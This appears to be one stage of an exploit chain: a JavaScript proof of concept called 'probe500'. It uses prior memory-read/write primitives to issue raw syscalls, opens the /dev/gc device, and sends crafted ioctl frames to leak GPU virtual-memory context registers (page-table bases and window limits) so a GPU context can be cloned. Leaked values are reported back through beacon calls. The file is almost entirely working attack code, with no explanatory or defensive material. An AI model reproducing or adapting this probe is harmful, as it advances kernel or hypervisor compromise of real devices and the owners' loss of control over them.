// probe500 — read the exact vmid0/vmid1 context values needed to clone vmid0.
// 0x28ec vmid0 PT base hi | 0x292b vmid0 window end lo | 0x292c end hi |
// 0x28ee vmid1 PT base hi
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const REGS = [0x28ec, 0x292b, 0x292c, 0x28ee];
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let vals = [-1, -1, -1, -1];
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg); write32(F + 0x14, 0); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 10;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  const i = (R - 1) >> 1;
  if (R >= 1 && R <= 8) {
    if ((R - 1) % 2 === 0) { copyreg(REGS[i]); return [FR('f' + i), CL('x' + i), ER]; }
    return [RD('r' + i), ER];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P500O', `fd=${fd}`); return false; }
  if (R >= 2 && R <= 8 && R % 2 === 0) {
    const i = (R - 2) / 2;
    vals[i] = oracle();
    beacon('P500V' + i, `0x${REGS[i].toString(16)}=0x${vals[i].toString(16)}`);
    return false;
  }
  if (R === 9) {
    let s = 'ptHi=0x' + vals[0].toString(16) + '|endLo=0x' + vals[1].toString(16) + '|endHi=0x' + vals[2].toString(16) + '|v1ptHi=0x' + vals[3].toString(16);
    beacon('P500', s);
    return false;
  }
  return false;
}
function poc_finish() {}
